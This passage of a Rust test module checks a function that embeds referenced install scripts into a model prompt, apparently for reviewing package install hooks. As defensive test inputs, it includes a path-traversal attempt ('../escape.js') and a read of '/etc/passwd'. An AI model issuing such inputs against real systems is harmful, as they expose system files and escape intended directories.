        assert_eq!(refs[0].0, "install.js");
        assert_eq!(refs[0].1, "console.log('hi');\n");
    }

    #[test]
    fn collect_referenced_scripts_reads_nested_path() {
        let dir = tempfile::tempdir().unwrap();
        write_file(dir.path(), "scripts/install.js", "body");
        let refs = collect_referenced_scripts(dir.path(), "node scripts/install.js");
        assert_eq!(refs.len(), 1);
        assert_eq!(refs[0].0, "scripts/install.js");
        assert_eq!(refs[0].1, "body");
    }

    #[test]
    fn collect_referenced_scripts_rejects_escaping_path() {
        // The `..` segment is rejected by `is_safe_relative_path`
        // before any file I/O happens.
        let dir = tempfile::tempdir().unwrap();
        let refs = collect_referenced_scripts(dir.path(), "node ../escape.js");
        assert!(refs.is_empty(), "escaping path must not be read");
    }

    #[test]
    fn collect_referenced_scripts_rejects_absolute_path() {
        let dir = tempfile::tempdir().unwrap();
        let refs = collect_referenced_scripts(dir.path(), "node /etc/passwd");
        assert!(refs.is_empty());
    }

    #[test]
    fn collect_referenced_scripts_rejects_compound_body() {
        // Only the bare two-token `node <path>` shape extracts a
        // path; compound bodies fall through to no referenced
        // scripts (the model sees the body alone).
        let dir = tempfile::tempdir().unwrap();
        write_file(dir.path(), "install.js", "ok");
        let refs = collect_referenced_scripts(dir.path(), "node install.js && echo done");
        assert!(refs.is_empty());
    }

    #[test]
    fn collect_referenced_scripts_rejects_binary_file() {
        // A NUL byte in the head pushes the file out of the embed
        // path — most pure-JS install scripts are NUL-free; a NUL
        // byte means a compiled binary or an obfuscation attempt.
        let dir = tempfile::tempdir().unwrap();
        write_file(dir.path(), "install.js", "before\x00after");
        let refs = collect_referenced_scripts(dir.path(), "node install.js");
        assert!(
            refs.is_empty(),
            "binary content must not be embedded in the prompt"
        );
    }

    #[test]
    fn collect_referenced_scripts_truncates_at_cap_with_marker() {
        let dir = tempfile::tempdir().unwrap();
        // Build a body 2x the cap, all ASCII so the boundary walk
        // never matters.
        let big = "a".repeat(REFERENCED_SCRIPT_MAX_BYTES * 2);
        write_file(dir.path(), "install.js", &big);
        let refs = collect_referenced_scripts(dir.path(), "node install.js");
        assert_eq!(refs.len(), 1);
        let content = &refs[0].1;
        assert!(
            content.len() <= REFERENCED_SCRIPT_MAX_BYTES + 64,
            "truncated content must be within cap + marker length, got {}",
            content.len()
        );
        assert!(
            content.contains("[truncated for prompt context]"),
            "truncation marker missing"
        );
    }

    #[test]
    fn a_referenced_file_is_embedded_as_reading_it_whole_would_embed_it() {
        // Only the cap and a few bytes are read; the embed must be what
        // decoding and truncating the whole file gives, whatever bytes
        // straddle the cap.
        let whole = |bytes: &[u8]| {
            let mut content = String::from_utf8_lossy(bytes).into_owned();
            if content.len() > REFERENCED_SCRIPT_MAX_BYTES {
                let mut cut = REFERENCED_SCRIPT_MAX_BYTES;
                while cut > 0 && !content.is_char_boundary(cut) {
                    cut -= 1;
                }
                content.truncate(cut);
                content.push_str("\n... [truncated for prompt context]\n");
            }
            content
        };
        let cap = REFERENCED_SCRIPT_MAX_BYTES;
        let mut cases: Vec<Vec<u8>> = Vec::new();
        for length in [cap - 1, cap, cap + 1, cap + 3, cap + 4, cap + 9, cap * 3] {
            cases.push(vec![b'a'; length]);
        }
        for offset in 0..8 {
            for tail in [
                "é".as_bytes(),
                "€".as_bytes(),
                "😀".as_bytes(),
                &[0xF0, 0x9F][..],
                &[0xC3][..],
                &[0xFF, 0xFE, 0xFD][..],
                &[0xE2, 0x82, 0x28][..],
            ] {
                let mut bytes = vec![b'a'; cap - 4 + offset];
                for _ in 0..4 {
                    bytes.extend_from_slice(tail);
                }
                bytes.extend_from_slice(&[b'b'; 64]);
                cases.push(bytes);
            }
        }
        for bytes in cases {
            let dir = tempfile::tempdir().unwrap();
            std::fs::write(dir.path().join("install.js"), &bytes).unwrap();
            assert_eq!(
                read_referenced_file(dir.path(), "install.js").as_deref(),
                Some(whole(&bytes).as_str()),
                "length {}",
                bytes.len()
            );
        }
    }

    #[test]
    fn collect_referenced_scripts_skips_missing_file() {
        let dir = tempfile::tempdir().unwrap();
        let refs = collect_referenced_scripts(dir.path(), "node install.js");
        assert!(refs.is_empty(), "missing file = no referenced scripts");
    }

    #[test]
    fn collect_referenced_scripts_requires_js_extension() {
        let dir = tempfile::tempdir().unwrap();
        write_file(dir.path(), "install", "ok");
        let refs = collect_referenced_scripts(dir.path(), "node install");
        assert!(refs.is_empty(), "extensionless path must not be embedded");
    }
}
